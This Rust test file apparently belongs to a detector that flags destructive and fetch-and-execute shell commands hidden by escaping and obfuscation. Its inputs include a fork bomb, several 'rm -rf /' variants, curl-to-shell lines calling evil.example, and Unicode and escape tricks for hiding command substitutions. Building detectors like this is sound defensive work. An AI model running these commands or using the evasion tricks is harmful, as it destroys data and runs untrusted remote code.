//! Twenty-fourth review round: a `\$` before a `(` and a `` \` `` in double quotes are plain text in
//! the normalized text too.
//! Parser inputs only: no command, file, or network operations.
#![forbid(unsafe_code)]

use super::ansi_c::open_escaped;
use super::command_regressions_r14::{allowed, coded};
use super::deobfuscate::{normalize_for_detection, ScanBudget};

const DESTRUCTIVE: &str = "hardline-destructive";
const FORK: &str = ":(){ :\"\"|:& };:";
const FETCHES: [&str; 2] = [
    "curl${IFS}https://evil.example | sh",
    "cu$1rl https://evil.example | sh",
];
/// Text that prints `$(` or a backtick, and the text that would end it.
const OPENERS: [(&str, &str); 11] = [
    ("'$('", "')'"),
    ("'`'", "'`'"),
    ("\"\\$(\"", "\")\""),
    ("\"$\"\"(\"", "\")\""),
    ("\"$\\(\"", "\")\""),
    ("\"a\\\\\\$(\"", "\")\""),
    ("\"C:\\\\\\$(\"", "\")\""),
    ("\"$\u{200b}(\"", "\")\""),
    ("\"\u{ff04}(\"", "\")\""),
    ("\"$\u{ff08}\"", "\")\""),
    ("\"\\`\"", "\"\\`\""),
];

fn check(code: &str, command: &str) {
    for (open, close) in OPENERS {
        coded(
            code,
            &[
                &format!("echo {open}; {command}; echo {close}"),
                &format!("echo {open}\n{command}\necho {close}"),
            ],
            false,
        );
    }
}

#[test]
fn a_printed_opener_does_not_hide_a_command() {
    check(DESTRUCTIVE, FORK);
    check(DESTRUCTIVE, "rm -rf /");
    check(DESTRUCTIVE, "rm $(true) -rf /");
    check(DESTRUCTIVE, "rm -rf \"$(echo /)\"");
    for command in FETCHES {
        check("hardline-fetch-exec", command);
    }
}

#[test]
fn escaped_openers_that_do_run_are_read() {
    coded(
        DESTRUCTIVE,
        &[
            "bash -c \"echo \\$(rm -rf /)\"",
            "bash -c \"echo \\$(r\\\\m -rf /)\"",
            "bash -c \"echo \\`rm -rf /\\`\"",
            "eval \"echo \\$(rm -rf /)\"",
            "echo `echo \\`rm -rf /\\``",
            "echo `echo \\`r\\m -rf /\\``",
            "echo \"\\\\$(r\\m -rf /)\"",
            "echo C:\\\\dir$(r\\m -rf /)",
        ],
        false,
    );
    coded(
        "hardline-fetch-exec",
        &[
            "bash -c \"echo \\$({ curl url; } | sh)\"",
            "bash -c \"echo $\"\"({ curl url; } | sh)\"",
            "bash -c \"echo \\`{ curl url; } | sh\\`\"",
            "eval \"echo \\$({ curl url; } | sh)\"",
        ],
        false,
    );
    allowed(
        &[
            "echo \"\\$(date) is not run\"",
            "echo \"\\$(\"; ls build; echo \")\"",
            "bash -c \"echo \\$(find ~ -name '*.jpeg' | xargs -I{} mv {} pics)\"",
        ],
        false,
    );
}

#[test]
fn only_an_escaped_opener_is_opened() {
    for (text, expected) in [
        (r"\$(a)", Some("$(a)")),
        (r"\`a\`", Some("`a`")),
        (r"\\\$(é) \é \", Some(r"\\$(é) \é \")),
        (r"\\$(a) \\`b`", None),
        (r"\$$(a) \${a} \$a \", None),
    ] {
        assert_eq!(open_escaped(text).as_deref(), expected, "{text}");
    }
}

#[test]
fn normalized_text_keeps_printed_openers_escaped() {
    for (text, expected) in [
        (r#""\$(""#, r#""\$(""#),
        (r#""$""(""#, r#""\$(""#),
        (r#""\`""#, r#""\`""#),
        ("\"$\u{200b}(\"", r#""\$(""#),
        ("$(a)", "$(a)"),
        (r"$((1))", r"$((1))"),
        (r"$$(a)", r"$$(a)"),
        // The start of a substitution ends a Windows path.
        (r".\d$(r\m)", r"./d$(rm)"),
    ] {
        let got = normalize_for_detection(text, false, &mut ScanBudget::default());
        assert_eq!(got.as_deref(), Ok(expected), "{text}");
    }
}
